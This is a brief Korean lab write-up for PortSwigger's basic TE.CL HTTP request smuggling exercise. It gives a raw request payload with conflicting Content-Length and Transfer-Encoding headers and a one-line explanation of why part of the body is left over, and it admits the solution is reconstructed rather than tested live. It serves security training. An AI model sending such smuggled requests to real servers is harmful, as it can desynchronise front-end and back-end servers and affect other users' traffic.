# HTTP 요청 스머글링: 기본 TE.CL 취약점

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

기본 TE.CL 취약점 익히기.

## 풀이

```
POST / HTTP/1.1
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

## 포인트

- 프론트는 청크, 백엔드는 CL=3으로 끊어 뒤가 남는다.
